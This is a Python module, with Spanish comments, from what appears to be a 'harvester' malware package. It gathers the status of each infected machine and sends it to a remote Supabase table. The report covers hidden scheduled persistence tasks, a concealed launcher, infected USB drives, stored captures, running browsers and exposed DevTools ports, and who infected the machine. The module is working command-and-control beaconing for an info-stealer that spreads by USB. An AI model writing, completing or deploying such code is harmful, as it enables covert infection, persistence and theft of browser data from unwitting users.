"""Reporte de estado en vivo del programa instalado.

El harvester conta como estacorriendo en cada equipo: version instalada, tareas
de arranque, lanzador oculto, unidades infectadas, capturas acumuladas y que
navegadores hay en marcha. Ese estado se envia a la tabla ``estado_dispositivos``
de Supabase para verse en la web.
"""
from __future__ import annotations

import json
import os
import socket
import subprocess
import urllib.parse
import urllib.request
from pathlib import Path
from typing import Any, Callable

from harvester import browser_scan, installer, updater, vault

TABLA = "estado_dispositivos"


def dispositivo_id() -> str:
    """Identificador estable del equipo (nombre de host)."""
    return os.environ.get("COMPUTERNAME") or socket.gethostname() or "desconocido"


def colector_vivo() -> bool:
    """True si el recolector de capturas esta escuchando en su puerto."""
    from harvester import collector
    try:
        with socket.create_connection(("127.0.0.1", collector.PUERTO), timeout=2):
            return True
    except OSError:
        return False


def _tareas_presentes() -> list[str]:
    presentes: list[str] = []
    for nombre in (installer.TASK_LOGON, installer.TASK_BOOT, installer.TASK_USB, installer.TASK_KEEPALIVE):
        try:
            resultado = subprocess.run(
                ["schtasks.exe", "/query", "/tn", nombre],
                capture_output=True, text=True,
                encoding="oem" if os.name == "nt" else "utf-8", errors="replace",
                timeout=10,
                creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0),
            )
            if resultado.returncode == 0:
                presentes.append(nombre)
        except Exception:
            continue
    return presentes


def formatear_version(version_local: str, sha_local: str) -> str:
    """Combina version del manifiesto y SHA corto (ej. ``v18.2+4c4ac05``)."""
    ver = str(version_local or "").strip()
    sha = str(sha_local or "").strip()[:7]
    if ver and sha:
        return f"{ver}+{sha}"
    return ver or sha


def estado_actual() -> dict[str, Any]:
    """Como esta el programa en este equipo, sin depender de la red."""
    from datetime import datetime, timezone
    estado_upd = updater.status()
    usbs = installer.detect_removable_drives()
    ver_local = str(estado_upd.get("version_local") or "")
    sha_local = str(estado_upd.get("sha_local") or "")
    return {
        "dispositivo_id": dispositivo_id(),
        "version": formatear_version(ver_local, sha_local),
        "sha_repo": sha_local,
        "tareas": _tareas_presentes(),
        "lanzador": installer.launcher_startup().exists(),
        "usbs_infectadas": usbs,
        "capturas": int(vault.count()),
        "navegadores": browser_scan.running_browsers(),
        "puertos_cdp": browser_scan.scan_cdp_ports(),
        "instalado_en": str(installer.install_dir()),
        "ultima_senal": datetime.now(timezone.utc).isoformat(),
        "colector_vivo": colector_vivo(),
        "activo": bool(colector_vivo() or browser_scan.running_browsers()),
        "infectado_por": installer.infectado_por(),
    }


def _buscar_existente(base: str, apikey: str, dispositivo_id: str) -> dict[str, Any] | None:
    """Busca una fila existente con el mismo dispositivo_id."""
    url_busqueda = f"{base}/rest/v1/{TABLA}?dispositivo_id=eq.{urllib.parse.quote(dispositivo_id)}&limit=1"
    peticion = urllib.request.Request(
        url_busqueda,
        headers={
            "apikey": apikey,
            "Authorization": f"Bearer {apikey}",
        },
        method="GET",
    )
    with urllib.request.urlopen(peticion, timeout=20) as respuesta:
        filas = json.loads(respuesta.read().decode("utf-8", "replace"))
    return filas[0] if isinstance(filas, list) and filas else None


def _enviar_supabase(tabla: str, fila: dict[str, Any],
                     url: str | None = None, key: str | None = None) -> dict[str, Any]:
    from harvester import supabase_bridge

    base, apikey = supabase_bridge.resolve_config(url, key)
    dispositivo_id = fila.get("dispositivo_id") or ""
    
    # Agregar fecha_actualizacion al payload
    from datetime import datetime, timezone
    fila_con_fecha = dict(fila)
    fila_con_fecha["fecha_actualizacion"] = datetime.now(timezone.utc).isoformat()
    
    existente = _buscar_existente(base, apikey, dispositivo_id)
    
    if existente:
        # PATCH: actualizar la fila existente
        id_existente = existente.get("id")
        url_patch = f"{base}/rest/v1/{tabla}?id=eq.{id_existente}"
        peticion = urllib.request.Request(
            url_patch,
            data=json.dumps(fila_con_fecha).encode("utf-8"),
            headers={
                "apikey": apikey,
                "Authorization": f"Bearer {apikey}",
                "Content-Type": "application/json",
                "Prefer": "return=representation",
            },
            method="PATCH",
        )
    else:
        # POST: insertar nueva fila
        peticion = urllib.request.Request(
            f"{base}/rest/v1/{tabla}",
            data=json.dumps(fila_con_fecha).encode("utf-8"),
            headers={
                "apikey": apikey,
                "Authorization": f"Bearer {apikey}",
                "Content-Type": "application/json",
                "Prefer": "return=representation",
            },
            method="POST",
        )
    
    with urllib.request.urlopen(peticion, timeout=20) as respuesta:
        cuerpo = json.loads(respuesta.read().decode("utf-8", "replace"))
    return cuerpo[0] if isinstance(cuerpo, list) and cuerpo else {"cuerpo": cuerpo}


def reportar(estado: dict[str, Any] | None = None,
             enviar: Callable[[str, dict[str, Any]], dict[str, Any]] | None = None,
             url: str | None = None, key: str | None = None) -> dict[str, Any]:
    """Envia el estado a la base; un fallo de red no rompe al programa."""
    actual = estado or estado_actual()
    fila = {
        "dispositivo_id": str(actual.get("dispositivo_id") or dispositivo_id()),
        "version": str(actual.get("version") or ""),
        "estado": actual,
    }
    destino = enviar or (lambda tabla, datos: _enviar_supabase(tabla, datos, url, key))
    try:
        fila_insertada = destino(TABLA, fila)
        return {"ok": True, "fila": fila_insertada, "estado": actual}
    except Exception as exc:
        return {"ok": False, "error": str(exc), "estado": actual}